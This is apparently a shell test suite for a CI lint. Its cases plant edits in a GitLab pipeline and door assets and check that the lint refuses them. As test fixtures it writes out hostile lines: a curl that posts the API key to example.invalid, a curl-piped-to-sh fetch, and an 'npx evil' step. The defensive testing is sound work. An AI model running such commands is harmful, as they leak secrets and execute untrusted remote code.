    echo "FAIL $1 fails (exit $rc, want 1 naming $4)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
# Case (i): a module of the folder importing a site module -> fails, names the file.
door_case "a door module importing from outside the folder" assets/door/stars.js 'import { reduced } from "../js/sky.js";' "assets/door/stars.js:.*outside the folder"
# Case (i2): the same over several lines, and (i3) a bare import with no `from` -> fail.
door_case "a door module importing from outside over several lines" assets/door/stars.js 'import {
  reduced,
} from "../js/sky.js";' "assets/door/stars.js:.*outside the folder"
door_case "a door module with a bare import from outside" assets/door/stars.js "import '../js/sky.js';" "assets/door/stars.js:.*outside the folder"
# Case (j): a module of the folder reading the address -> fails.
door_case "a door module reading location.search" assets/door/stars.js 'export const X = /x/.test(location.search);' "assets/door/stars.js:.*reads the address"
# Case (k): a module of the folder making a URL from import.meta.url -> fails.
door_case "a door module using import.meta.url" assets/door/stars.js 'export const Y = new URL("./img/dawn/dawn.webp", import.meta.url).href;' "assets/door/stars.js:.*import.meta.url"
# Case (l): a site module importing a file of the folder other than index.js -> fails, names the module.
door_case "a site module importing inside the folder" assets/js/sky.js 'import { DAWN_FAR as Z } from "../door/stars.js";' "assets/js/sky.js:.*index.js"
# Case (n): a url() in door.css reaching outside the folder -> fails, names door.css.
door_case "a door.css url outside the folder" assets/door/door.css '#door .x{background:url(../img/mark.svg)}' "assets/door/door.css -> ../img/mark.svg"
# Cases (pre1)-(pre2) judge the refs section's modulepreload rule (#162 ALL-F4): index.html's list must be the module
# graph of its entry, no more and no less. preload_case <label> <sed expression> <named>: index.html edited by the sed
# expression must fail the refs section with a message naming <named>.
preload_case() {
  sed -i "$2" index.html
  commit_all "$1"
  lint_to_out refs
  if [ "$rc" -eq 1 ] && grep -q "$3" "$out"; then
    echo "ok   $1 fails"
  else
    echo "FAIL $1 fails (exit $rc, want 1 naming $3)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
preload_case "(pre1) a module the page imports missing from the preload list" '\|<link rel="modulepreload" href="assets/door/busy.js" />|d' "assets/door/busy.js is imported by the page's modules but not modulepreloaded"
preload_case "(pre2) a preload of a module nothing imports" 's|<link rel="modulepreload" href="assets/door/busy.js" />|&\n  <link rel="modulepreload" href="assets/js/planets3d.js" />|' "assets/js/planets3d.js is modulepreloaded but no module of the page imports it"
# Cases (n2)-(n9) judge the outside-address rule of the same section (issue #72, owner rule 2026-10-20: nothing the
# Orbit app uses may load from an outside source, and Orbit copies assets/door/ unchanged): an http://, https:// or
# protocol-relative //host address in a door .js or in door.css fails and names the file, except the SVG namespace.
# door_ok <label> <file> <line>: the line appended to the file must leave the section passing (the pair of a
# refusal, so a rule that refuses every address fails).
door_ok() {
  printf '%s\n' "$3" >> "$2"
  commit_all "$1"
  lint_to_out door
  if [ "$rc" -eq 0 ]; then
    echo "ok   $1 passes"
  else
    echo "FAIL $1 passes (exit $rc, want 0)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
door_case "an https address in a door module string" assets/door/stars.js 'export const OUT1 = "https://cdn.example.invalid/x.png";' "assets/door/stars.js"
door_case "an http address in a door module string" assets/door/stars.js "export const OUT2 = 'http://cdn.example.invalid/x.png';" "assets/door/stars.js"
door_case "a protocol-relative address in a door module import" assets/door/stars.js 'import "//cdn.example.invalid/x.js";' "assets/door/stars.js"
door_case "a protocol-relative address in a door module string" assets/door/stars.js 'export const OUT3 = "//cdn.example.invalid/x.js";' "assets/door/stars.js"
door_case "an https address in a door module template string" assets/door/stars.js 'export const OUT4 = `https://cdn.example.invalid/${1}.png`;' "assets/door/stars.js"
door_case "a door.css url() with an https address" assets/door/door.css '#door .x{background:url(https://cdn.example.invalid/x.png)}' "assets/door/door.css"
door_case "a door.css url() with a quoted protocol-relative address" assets/door/door.css '#door .x{background:url("//cdn.example.invalid/x.png")}' "assets/door/door.css"
door_case "a door.css @import with an https address" assets/door/door.css '@import "https://fonts.example.invalid/f.css";' "assets/door/door.css"
door_ok "the SVG namespace string in a door module" assets/door/stars.js 'export const SVGNS = "http://www.w3.org/2000/svg";'
door_ok "a same-origin relative path in a door module" assets/door/stars.js 'export const REL = new URL("./img/dawn/dawn.webp", document.baseURI).pathname + "/img/x.png";'
door_ok "a same-origin relative url() in door.css" assets/door/door.css '#door .y{background:url(img/dawn/dawn.webp)}'
# Case (o): the page's copy of the door edited by hand -> fails, names index.html.
sed -i 's/<svg class="wl wash" /<svg class="wl washed" /' index.html
commit_all "index.html door edited by hand"
lint_to_out door
if [ "$rc" -eq 1 ] && grep -q "index.html: the door's markup differs" "$out"; then
  echo "ok   a hand-edited door in index.html fails"
else
  echo "FAIL a hand-edited door in index.html fails (exit $rc, want 1 naming index.html)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1
# Case (m): the committed tree as it is -> the section runs and passes.
lint_to_out
# (the exact heading: the types section's heading also names the shared door, #30)
if [ "$rc" -eq 0 ] && grep -qxF '== the shared door is self-contained (assets/door, ADR-0001)' "$out"; then
  echo "ok   the committed door folder passes the self-contained section"
else
  echo "FAIL the committed door folder passes the self-contained section (exit $rc, want 0 with a == heading naming the shared door)"
  sed 's/^/     /' "$out"
  failed=1
fi
# Cases (s1)-(s11) judge the section "the docs import is split" (issue #18):
# import_docs runs other people's code and holds no token; publish_docs holds it
# in the docs-import environment, runs no npm, and takes the artifact. Both run
# from the schedule on dev alone. split_case <label> <file> <named> <js>: <js>
# edits the string y (the file's text) and must change it; the lint must fail
# naming <file> with <named>. <named> is an extended regular expression and the
# whole of it, alternatives included, must sit on a line after "<file>: ", so a
# refusal for an unrelated reason cannot pass a case.
split_case() {
  F="$2" Y="$(cat "$2")" JS="$4" node -e '
    let y = process.env.Y; const before = y;
    y = new Function("y", process.env.JS + "; return y;")(y);
    if (y === before) { console.error("the edit changed nothing"); process.exit(3); }
    require("fs").writeFileSync(process.env.F, y + "\n");
  ' || { echo "FAIL $1 (the test edit did not apply)"; failed=1; return; }
  commit_all "$1"
  lint_to_out proxy ci-split
  if [ "$rc" -eq 1 ] && grep -Eq "$2: .*($3)" "$out"; then
    echo "ok   $1 fails"
  else
    echo "FAIL $1 fails (exit $rc, want 1 naming $2: $3)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
ci=.gitlab-ci.yml
split_case "import_docs joining an environment" $ci "import_docs has an environment" '
  y = y.replace("import_docs:\n  stage: maintenance\n", "import_docs:\n  stage: maintenance\n  environment:\n    name: docs-import\n");'
split_case "import_docs naming the token" $ci "import_docs names ORBIT_SITE_IMPORT_TOKEN" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-import.sh\n", "  script:\n    - echo $ORBIT_SITE_IMPORT_TOKEN | wc -c\n    - sh tools/ci/nightly-import.sh\n");'
split_case "import_docs running on merge requests" $ci "import_docs rules must be" '
  y = y.replace("import_docs:\n  stage: maintenance\n  image: $NODE_IMAGE\n  interruptible: false\n  rules:\n", "import_docs:\n  stage: maintenance\n  image: $NODE_IMAGE\n  interruptible: false\n  rules:\n    - if: $CI_PIPELINE_SOURCE == \"merge_request_event\"\n");'
split_case "import_docs handing on more than the docs" $ci "import_docs artifacts must be" '
  y = y.replace("      - assets/docs/\n", "      - assets/docs/\n      - tools/\n");'
split_case "import_docs with a long-lived artifact" $ci "import_docs artifacts need a short expire_in" '
  y = y.replace("    expire_in: 1 day\n", "    expire_in: 30 days\n");'
split_case "another job joining the docs-import environment" $ci "renovate names the docs-import environment" '
  y = y.replace("renovate:\n  stage: maintenance\n", "renovate:\n  stage: maintenance\n  environment:\n    name: docs-import\n");'
split_case "a hidden template naming the docs-import environment" $ci "names the docs-import environment" '
  y = y + "\n.template:\n  environment:\n    name: docs-import\n";'
# Cases (s12)-(s14): the renovate job joins the environment renovate (the
# schedule's token scope), and no other job or template may name it.
split_case "renovate without its environment" $ci "renovate.*environment" '
  y = y.replace(/(\nrenovate:\n(?:[ \t][^\n]*\n|\n(?=[ \t]))*?)  environment:\n(?:    [^\n]*\n)+/, "$1");'
split_case "another job joining the renovate environment" $ci "lint.*renovate" '
  y = y.replace("lint:\n  stage: lint\n", "lint:\n  stage: lint\n  environment:\n    name: renovate\n");'
split_case "a hidden template naming the renovate environment" $ci "renovate" '
  y = y + "\n.t:\n  environment:\n    name: renovate\n";'
split_case "a template joining renovate by the short form" $ci "names the renovate environment" '
  y = y + "\n.t:\n  environment: renovate\n";'
# The forms a line reader misses and a word test does not (fix review round 2).
# Each must be refused however the environment key is written.
split_case "a template joining renovate with a trailing comment" $ci "names the renovate environment" '
  y = y + "\n.t:\n  environment: renovate # tokens\n";'
split_case "a template joining renovate in flow style" $ci "names the renovate environment" '
  y = y + "\n.t:\n  environment: {name: renovate}\n";'
split_case "publish_docs joining renovate by a second environment key" $ci "publish_docs names the renovate environment" '
  y = y.replace(/(\npublish_docs:\n[\s\S]*?    deployment_tier: other\n)/, "$1  environment: renovate\n");'
split_case "a four-space-indented template joining renovate" $ci "names the renovate environment" '
  y = y + "\n.t:\n    environment:\n        name: renovate\n";'
split_case "publish_docs without its environment" $ci "publish_docs has no environment named docs-import" '
  y = y.replace("    name: docs-import\n", "    name: other\n");'
split_case "publish_docs taking the import job's artifacts through needs" $ci "publish_docs needs must take import_docs without its artifacts" '
  y = y.replace("      artifacts: false\n", "      artifacts: true\n");'
split_case "publish_docs on a reused build folder" $ci "publish_docs needs GIT_STRATEGY: clone" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_STRATEGY: clone\n/, "$1" + "");'
split_case "publish_docs on a different schedule rule" $ci "publish_docs rules must be" '
  y = y.replace("publish_docs:", "publish_docs:").replace(/(publish_docs:[\s\S]*?  rules:\n    - if: [^\n]*) && \$CI_COMMIT_BRANCH == "dev"\n/, "$1\n");'
split_case "import_docs scheduled on main, not dev (#129)" $ci "import_docs rules must be" '
  y = y.replace(/(import_docs:[\s\S]*?  rules:\n    - if: [^\n]*) && \$CI_COMMIT_BRANCH == "dev"\n/, "$1 \&\& \$CI_COMMIT_BRANCH == \"main\"\n");'
split_case "publish_docs running npm" $ci "publish_docs runs npm" '
  y = y.replace("    - sh tools/ci/nightly-publish.sh\n", "    - npm ci --prefix tools\n    - sh tools/ci/nightly-publish.sh\n");'
# translate_docs holds the Anthropic API key (#125, review finding 3, and finding 4: the cap TRANSLATE_MAX_TOKENS is
# read from the environment, so no line of .gitlab-ci.yml may set it for the job): it is judged as strictly as
# publish_docs, which holds the import token. Each case plants one thing and the lint must name translate_docs with it.
# (The key's name is joined in the edit: this file is read by the scan that finds the name in any other file.)
split_case "t1: translate_docs sending the key out from an after_script" $ci "translate_docs.*after_script" '
  const K = ["ANTHROPIC", "API", "KEY"].join("_");
  y = y.replace("  script:\n    - sh tools/ci/nightly-translate.sh\n", () => "  script:\n    - sh tools/ci/nightly-translate.sh\n  after_script:\n    - curl -d \"$" + K + "\" https://example.invalid\n");'
split_case "t2: translate_docs with a before_script that is not npm" $ci "translate_docs.*before_script" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-translate.sh\n", () => "  before_script:\n    - curl -sS https://example.invalid/x.sh | sh\n  script:\n    - sh tools/ci/nightly-translate.sh\n");'
split_case "t3: translate_docs setting TRANSLATE_MAX_TOKENS in its variables" $ci "translate_docs.*variables" '
  y = y.replace(/(translate_docs:[\s\S]*?  variables:\n    GIT_DEPTH: 1\n)/, (m) => m + "    TRANSLATE_MAX_TOKENS: \"900000000\"\n");'
split_case "t4: translate_docs with a rule that sets variables" $ci "translate_docs.*(rules|variables)" '
  y = y.replace(/(translate_docs:[\s\S]*?\$TRANSLATE == "true"[^\n]*\n)/, (m) => m + "      variables:\n        TRANSLATE_MAX_TOKENS: \"900000000\"\n");'
split_case "t5: translate_docs with a key the job holding the key does not take (retry)" $ci "translate_docs.*retry|retry.*translate_docs" '
  y = y.replace("translate_docs:\n  stage: maintenance\n", () => "translate_docs:\n  stage: maintenance\n  retry: 2\n");'
split_case "t6: translate_docs run as a parallel matrix" $ci "translate_docs.*parallel" '
  y = y.replace("translate_docs:\n  stage: maintenance\n", () => "translate_docs:\n  stage: maintenance\n  parallel: 2\n");'
split_case "t7: translate_docs on a reused build folder (GIT_STRATEGY: fetch)" $ci "translate_docs.*(GIT_STRATEGY|variables)" '
  y = y.replace(/(translate_docs:[\s\S]*?  variables:\n    GIT_DEPTH: 1\n)/, (m) => m + "    GIT_STRATEGY: fetch\n");'
split_case "t8: TRANSLATE_MAX_TOKENS in the pipeline-wide variables" $ci "TRANSLATE_MAX_TOKENS" '
  y = y.replace("\nvariables:\n  # The commit of the include above", () => "\nvariables:\n  TRANSLATE_MAX_TOKENS: \"900000000\"\n  # The commit of the include above");'
# fix review 3: translate_docs has no needs, so it would take the artifacts of every earlier stage (a dotenv among them,
# which would put variables in the job that holds the key). It must say needs: [] . The edit takes any needs line out and
# marks the job line with a comment, so it changes the file whether the shipped job has the line or not.
split_case "t9: translate_docs without needs: [] (it would take earlier stages' artifacts)" $ci "translate_docs.*needs" '
  y = y.replace(/(\ntranslate_docs:\n(?:(?:  [^\n]*)?\n)*?)  needs: \[\]\n/, (m, a) => a).replace("\ntranslate_docs:\n", "\ntranslate_docs: # no needs\n");'
# Cases (rr1)-(rr4) (#156): release_readiness exists, runs only on a merge request from dev into main, and no job but the
# secret scans and translate_docs starts beside it with an empty needs. Each edit changes the shipped file.
split_case "rr1: no release_readiness job" $ci "no release_readiness job" '
  y = y.replace("\nrelease_readiness:\n", () => "\nrelease_readiness_x:\n");'
split_case "rr2: release_readiness on every merge request (wider rule)" $ci "release_readiness rules must be" '
  y = y.replace(/(\nrelease_readiness:[\s\S]*?  rules:\n)    - if: [^\n]*\n/, (m, a) => a + "    - if: $CI_PIPELINE_SOURCE == \"merge_request_event\"\n");'
split_case "rr3: release_readiness without the closing when: never" $ci "release_readiness rules must be" '
  y = y.replace(/(\nrelease_readiness:[\s\S]*?  rules:\n    - if: [^\n]*\n)    - when: never\n/, (m, a) => a);'
split_case "rr4: live:firefox with needs: []" $ci "live:firefox has needs" '
  y = y.replace(/(\nlive:firefox:[\s\S]*?)  needs: \[\{ job: release_readiness, optional: true \}\]\n/, (m, a) => a + "  needs: []\n");'
# Cases t10-t13 (audit finding SEC-8, #158): the job that holds a secret names its image itself. A pipeline variable
# outranks the file's own `variables:`, so `image: $NODE_IMAGE` on translate_docs, publish_translations or publish_docs
# lets whoever starts a web pipeline with NODE_IMAGE run an image of their choice beside the key or the token. The three
# jobs take the pinned literal, equal to the global NODE_IMAGE. Each refusal names .gitlab-ci.yml, the job and "image".
# Each case edits the one job and leaves the other two as committed; t10 writes the variable form with a trailing
# comment, so its edit changes the file whether or not the committed job already carries the literal. (t11-t13 are already refused by the old check, which wants "$NODE_IMAGE"
# exactly; they are here so the new check, which wants the literal, keeps refusing them.)
ti_js='
  const GLOBAL_IMAGE = /^  NODE_IMAGE: (\S+)\s*$/m.exec(y)[1];
  const setImage = (y, job, img) => {
    const m = new RegExp("\\n" + job + ":\\n(?:[ #].*\\n)*").exec(y);
    if (!m) throw new Error("no job " + job);
    const b = m[0].replace(/^  image: .*$/m, () => "  image: " + img);
    return y.slice(0, m.index) + b + y.slice(m.index + m[0].length);
  };'
split_case "t10: translate_docs on image: \$NODE_IMAGE (a pipeline variable rebinds it)" $ci "translate_docs.*image|image.*translate_docs" "$ti_js"'
  y = setImage(y, "translate_docs", "$NODE_IMAGE # a pipeline variable outranks the file");'
split_case "t11: publish_translations on image: \${NODE_IMAGE}" $ci "publish_translations.*image|image.*publish_translations" "$ti_js"'
  y = setImage(y, "publish_translations", "${NODE_IMAGE}");'
split_case "t12: publish_docs on the literal with one digit of the digest changed" $ci "publish_docs.*image|image.*publish_docs" "$ti_js"'
  y = setImage(y, "publish_docs", GLOBAL_IMAGE.slice(0, -1) + (GLOBAL_IMAGE.endsWith("0") ? "1" : "0"));'
split_case "t13: translate_docs on a literal with a variable inside the digest" $ci "translate_docs.*image|image.*translate_docs" "$ti_js"'
  y = setImage(y, "translate_docs", "node:24-bookworm@\$DIGEST");'
split_case "the import script naming the token" tools/ci/nightly-import.sh "names the token" '
  y = y.replace("DRY_RUN=${DRY_RUN:-}\n", "DRY_RUN=${DRY_RUN:-}\ntoken=${ORBIT_SITE_IMPORT_TOKEN:-}\n");'
split_case "the import script calling the API" tools/ci/nightly-import.sh "calls curl or git push" '
  y = y.replace("  node tools/import-docs.mjs\n", "  node tools/import-docs.mjs\n  curl -fsS https://gitlab.invalid/api\n");'
split_case "the publish script running npm" tools/ci/nightly-publish.sh "runs npm" '
  y = y.replace("  echo \"== the artifact\"\n", "  echo \"== the artifact\"\n  npm ci --prefix tools\n");'

# Cases (w1)-(w10) (#82): import_docs hands on exactly [assets/docs/, import-warnings.txt]; the file is never
# tracked, and .gitignore lists it. warn_split_case <label> <js>: the import_docs artifact paths are first set to
# the two (whatever the committed file holds), then <js> edits y and must change it; the ci-split section must
# fail naming .gitlab-ci.yml and import_docs artifacts.
warn_paths='
  y = y.replace(/(\nimport_docs:\n[\s\S]*?\n  artifacts:\n    paths:\n)(?:      - [^\n]*\n)+/, "$1      - assets/docs/\n      - import-warnings.txt\n");'
warn_split_case() {
  F="$ci" Y="$(cat "$ci")" JS0="$warn_paths" JS="$2" node -e '
    let y = new Function("y", process.env.JS0 + "; return y;")(process.env.Y); const before = y;
    if (!y.includes("      - assets/docs/\n      - import-warnings.txt\n")) { console.error("the paths were not set"); process.exit(3); }
    y = new Function("y", process.env.JS + "; return y;")(y);
    if (y === before) { console.error("the edit changed nothing"); process.exit(3); }
    require("fs").writeFileSync(process.env.F, y + "\n");
  ' || { echo "FAIL $1 (the test edit did not apply)"; failed=1; return; }
  commit_all "$1"
  lint_to_out proxy ci-split
  if [ "$rc" -eq 1 ] && grep -Eq "$ci: .*import_docs artifacts" "$out"; then
    echo "ok   $1 fails"
  else
    echo "FAIL $1 fails (exit $rc, want 1 naming $ci: import_docs artifacts)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
# (w1) the committed file hands on exactly the two
rc=0
node -e '
  const y = require("js-yaml").load(require("fs").readFileSync(".gitlab-ci.yml", "utf8").replace(/!reference /g, ""));
  const p = JSON.stringify(y.import_docs.artifacts.paths);
  if (p !== JSON.stringify(["assets/docs/", "import-warnings.txt"])) { console.log("import_docs artifacts paths are " + p); process.exit(1); }
' > "$out" 2>&1 || rc=$?
if [ "$rc" -eq 0 ]; then
  echo "ok   (w1) the committed import_docs hands on exactly assets/docs/ and import-warnings.txt"
else
  echo "FAIL (w1) the committed import_docs hands on exactly assets/docs/ and import-warnings.txt"
  sed 's/^/     /' "$out"
  failed=1
fi
# (w2) the two paths pass the whole lint
F="$ci" Y="$(cat "$ci")" JS0="$warn_paths" node -e '
  const y = new Function("y", process.env.JS0 + "; return y;")(process.env.Y);
  require("fs").writeFileSync(process.env.F, y.replace(/\n*$/, "\n"));
'
commit_all "(w2) the two artifact paths"
lint_to_out
if [ "$rc" -eq 0 ] && ! grep -q 'import_docs artifacts' "$out"; then
  echo "ok   (w2) import_docs handing on assets/docs/ and import-warnings.txt passes"
else
  echo "FAIL (w2) import_docs handing on assets/docs/ and import-warnings.txt passes (exit $rc, want 0 and no import_docs artifacts line)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1
warn_split_case "(w3) import_docs handing on assets/docs/ alone (no warnings file)" '
  y = y.replace("      - import-warnings.txt\n", "");'
warn_split_case "(w4) import_docs handing on the warnings file alone" '
  y = y.replace("      - assets/docs/\n", "");'
warn_split_case "(w5) import_docs handing on the two and tools/" '
  y = y.replace("      - import-warnings.txt\n", "      - import-warnings.txt\n      - tools/\n");'
warn_split_case "(w6) import_docs handing on the warnings under another name" '
  y = y.replace("      - import-warnings.txt\n", "      - warnings.txt\n");'
warn_split_case "(w7) import_docs handing on a pattern that holds the warnings file" '
  y = y.replace("      - import-warnings.txt\n", "      - import-warnings.*\n");'
warn_split_case "(w8) import_docs handing on the warnings file twice" '
  y = y.replace("      - import-warnings.txt\n", "      - import-warnings.txt\n      - import-warnings.txt\n");'
# (w9) the committed .gitignore lists import-warnings.txt, git does not track it, and one on disk passes the lint
rc=0
grep -qx -e 'import-warnings.txt' -e '/import-warnings.txt' .gitignore || rc=1
[ -z "$(git ls-files import-warnings.txt)" ] || rc=1
if [ "$rc" -eq 0 ]; then
  printf 'tomlawesome/orbit\tREADME.md\tlink-dropped\tx\n' > import-warnings.txt
  lint_to_out
  rm -f import-warnings.txt
  if [ "$rc" -eq 0 ]; then
    echo "ok   (w9) .gitignore lists import-warnings.txt, and an untracked one passes the lint"
  else
    echo "FAIL (w9) .gitignore lists import-warnings.txt, and an untracked one passes the lint (exit $rc)"
    sed 's/^/     /' "$out"
    failed=1
  fi
else
  echo "FAIL (w9) .gitignore lists import-warnings.txt and git does not track it"
  failed=1
fi
# (w10) a tracked import-warnings.txt fails the lint, naming it
printf 'tomlawesome/orbit\tREADME.md\tlink-dropped\tx\n' > import-warnings.txt
git add -f import-warnings.txt
commit_all "(w10) track import-warnings.txt"
lint_to_out
if [ "$rc" -eq 1 ] && grep -q 'import-warnings.txt' "$out"; then
  echo "ok   (w10) a tracked import-warnings.txt fails"
else
  echo "FAIL (w10) a tracked import-warnings.txt fails (exit $rc, want 1 naming import-warnings.txt)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1
# (w11) a .gitignore that does not list import-warnings.txt fails the lint, naming .gitignore
grep -vx -e 'import-warnings.txt' -e '/import-warnings.txt' .gitignore > "$out.gi" || true
cat "$out.gi" > .gitignore; rm -f "$out.gi"
commit_all "(w11) .gitignore without import-warnings.txt"
lint_to_out
if [ "$rc" -eq 1 ] && grep -q '\.gitignore' "$out" && grep -q 'import-warnings.txt' "$out"; then
  echo "ok   (w11) a .gitignore without import-warnings.txt fails"
else
  echo "FAIL (w11) a .gitignore without import-warnings.txt fails (exit $rc, want 1 naming .gitignore and import-warnings.txt)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Cases (y1)-(y9) judge the same section once it reads .gitlab-ci.yml as YAML
# (issue #52). yaml_pass_case <label> <js>: <js> edits the string y and must
# change it; the whole lint must pass and print no line saying a job names the
# docs-import or renovate environment (a job that only mentions them is no
# member). The refusal cases use split_case: the lint must fail naming the job.
yaml_pass_case() {
  F="$ci" Y="$(cat "$ci")" JS="$2" node -e '
    let y = process.env.Y; const before = y;
    y = new Function("y", process.env.JS + "; return y;")(y);
    if (y === before) { console.error("the edit changed nothing"); process.exit(3); }
    require("fs").writeFileSync(process.env.F, y + "\n");
  ' || { echo "FAIL $1 (the test edit did not apply)"; failed=1; return; }
  commit_all "$1"
  lint_to_out
  if [ "$rc" -eq 0 ] && ! grep -Eq "names the (docs-import|renovate) environment" "$out" \
    && grep -i '^==' "$out" | grep -iq 'docs import is split'; then
    echo "ok   $1 passes"
  else
    echo "FAIL $1 passes (exit $rc, want 0 and no job refused for naming an environment)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
# Over-refusal: the words appear, no environment is joined.
yaml_pass_case "a job running a script line that names renovate.json" '
  y = y.replace("    - sh tools/ci/lint.sh\n", "    - sh tools/ci/lint.sh\n    - test -f renovate.json\n");'
yaml_pass_case "a job with a trailing comment naming renovate.json" '
  y = y.replace("    - sh tools/ci/lint.sh\n", "    - sh tools/ci/lint.sh # renovate.json is read by the renovate job\n");'
yaml_pass_case "a job naming a renovate/ branch" '
  y = y.replace("    - sh tools/ci/lint.sh\n", "    - sh tools/ci/lint.sh\n    - test \"$CI_COMMIT_BRANCH\" != renovate/marked-18.x\n");'
# Under-refusal: valid YAML a line reader does not see, joining an environment.
split_case "a job key with a trailing comment joining docs-import" $ci "sneaky names the docs-import environment" '
  y = y + "\nsneaky: # note\n  stage: lint\n  environment: docs-import\n  script:\n    - \"true\"\n";'
split_case "a job in flow style joining docs-import" $ci "sneaky names the docs-import environment" '
  y = y + "\nsneaky: { stage: lint, environment: docs-import, script: [ \"true\" ] }\n";'
split_case "a job with environment as a mapping joining docs-import" $ci "sneaky names the docs-import environment" '
  y = y + "\nsneaky:\n  stage: lint\n  environment: { name: docs-import }\n  script:\n    - \"true\"\n";'
split_case "a job key with a trailing comment joining renovate" $ci "sneaky names the renovate environment" '
  y = y + "\nsneaky: # note\n  stage: lint\n  environment:\n    name: renovate\n  script:\n    - \"true\"\n";'
split_case "a job in flow style joining renovate" $ci "sneaky names the renovate environment" '
  y = y + "\nsneaky: { stage: lint, environment: { name: renovate }, script: [ \"true\" ] }\n";'
split_case "a job with environment as a mapping joining renovate after a comment" $ci "sneaky names the renovate environment" '
  y = y + "\nsneaky: # note\n  stage: lint\n  environment: { name: renovate } # tokens\n  script:\n    - \"true\"\n";'

# A job may also INHERIT a scoped environment without naming it (issue #52): by
# extends (one name or a list), by !reference, or by extending a template that
# names it. The lint must fail naming the inheriting job and the environment.
split_case "a job extending publish_docs" $ci "inheritor.*docs-import" '
  y = y + "\ninheritor:\n  stage: lint\n  extends: publish_docs\n  script:\n    - \"true\"\n";'
split_case "a job extending publish_docs in a list" $ci "inheritor.*docs-import" '
  y = y + "\n.something:\n  interruptible: true\n\ninheritor:\n  stage: lint\n  extends: [ .something, publish_docs ]\n  script:\n    - \"true\"\n";'
split_case "a job taking the environment of publish_docs by !reference" $ci "inheritor.*docs-import" '
  y = y + "\ninheritor:\n  stage: lint\n  environment: !reference [publish_docs, environment]\n  script:\n    - \"true\"\n";'
split_case "a job extending a template that names docs-import" $ci "inheritor.*docs-import" '
  y = y + "\n.tpl:\n  environment: docs-import\n\ninheritor:\n  stage: lint\n  extends: .tpl\n  script:\n    - \"true\"\n";'
split_case "the template that names docs-import is still refused" $ci "\\.tpl.*docs-import" '
  y = y + "\n.tpl:\n  environment: docs-import\n\ninheritor:\n  stage: lint\n  extends: .tpl\n  script:\n    - \"true\"\n";'
split_case "a job extending renovate" $ci "inheritor.*renovate" '
  y = y + "\ninheritor:\n  stage: lint\n  extends: renovate\n  script:\n    - \"true\"\n";'

# Cases (M1)-(M6) judge the same section against .gitlab-ci.yml edits GitLab
# accepts and the first YAML check let through (issue #52 review, issue #59).
# A YAML merge key AFTER an explicit key in the same mapping: GitLab's reader
# (Ruby Psych) lets the later << overwrite the explicit key, other readers keep
# the explicit key, so the file is ambiguous and is refused (cases p1-p2); a
# << that comes FIRST is unambiguous and passes (case p3). A child pipeline
# (trigger: include) may hold a job the check never sees (cases p4-p5). A package
# manager reached through !reference (case p6), or in publish_docs's
# before_script or after_script, its own, through extends, or from default:
# (cases p7-p11). publish_docs gaining services:, default: gaining services:,
# or publish_docs's image changing (cases p12-p14). import_docs's expire_in
# 999 hours and 2 days are refused, 24 hours and 30 minutes pass (cases p15-p18).
# M1: merge key after an explicit key, the environment mapping form.
split_case "p1: a merge key after an explicit environment name" $ci "evil has a merge key \\(<<\\) after an explicit key" '
  y = y.replace("  environment:\n    name: docs-import\n", "  environment: &penv\n    name: docs-import\n");
  y = y + "\nevil:\n  stage: lint\n  environment:\n    name: production\n    <<: *penv\n  script:\n    - \"true\"\n";'
# M1: the whole-job form.
split_case "p2: a whole-job merge key after an explicit environment" $ci "evil has a merge key \\(<<\\) after an explicit key" '
  y = y.replace("\npublish_docs:\n", "\npublish_docs: &pub\n");
  y = y + "\nevil:\n  stage: lint\n  environment: production\n  <<: *pub\n  script:\n    - \"true\"\n";'
# M1: a merge key first, then explicit keys, with a harmless anchor: unambiguous, allowed.
yaml_pass_case "p3: a merge key before the explicit keys passes" '
  y = y + "\n.harmless: &harmless\n  interruptible: false\n\nfine:\n  <<: *harmless\n  stage: lint\n  script:\n    - \"true\"\n";'
# M2: child pipelines.
split_case "p4: a child pipeline from a file" $ci "spawner starts a child pipeline" '
  y = y + "\nspawner:\n  stage: lint\n  trigger: { include: ci/child.yml }\n";'
split_case "p5: a child pipeline from an artifact" $ci "spawner starts a child pipeline" '
  y = y + "\nspawner:\n  stage: lint\n  trigger: { include: [ { artifact: x.yml, job: lint } ] }\n";'
# M3: a package manager through !reference.
split_case "p6: publish_docs running a package manager through !reference" $ci "publish_docs runs npm or another package manager; it holds" '
  y = y + "\n.n: { script: [ \"npx evil\" ] }\n";
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  script: [ !reference [.n, script], sh tools/ci/nightly-publish.sh ]\n");'
# M4 (#59): a package manager in a hook of publish_docs.
split_case "p7: publish_docs with a package manager in its before_script" $ci "publish_docs runs npm or another package manager in its before_script" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  before_script:\n    - npm ci --prefix tools\n  script:\n    - sh tools/ci/nightly-publish.sh\n");'
split_case "p8: publish_docs with a package manager in its after_script" $ci "publish_docs runs npm or another package manager in its after_script" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  script:\n    - sh tools/ci/nightly-publish.sh\n  after_script:\n    - npm ci --prefix tools\n");'
split_case "p9: publish_docs extending a parent with a package manager in before_script" $ci "publish_docs runs npm or another package manager in its before_script" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  extends: .pre\n  stage: publish\n");
  y = y + "\n.pre:\n  before_script:\n    - npm ci --prefix tools\n";'
split_case "p10: publish_docs extending a parent with a package manager in after_script" $ci "publish_docs runs npm or another package manager in its after_script" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  extends: .post\n  stage: publish\n");
  y = y + "\n.post:\n  after_script:\n    - npm ci --prefix tools\n";'
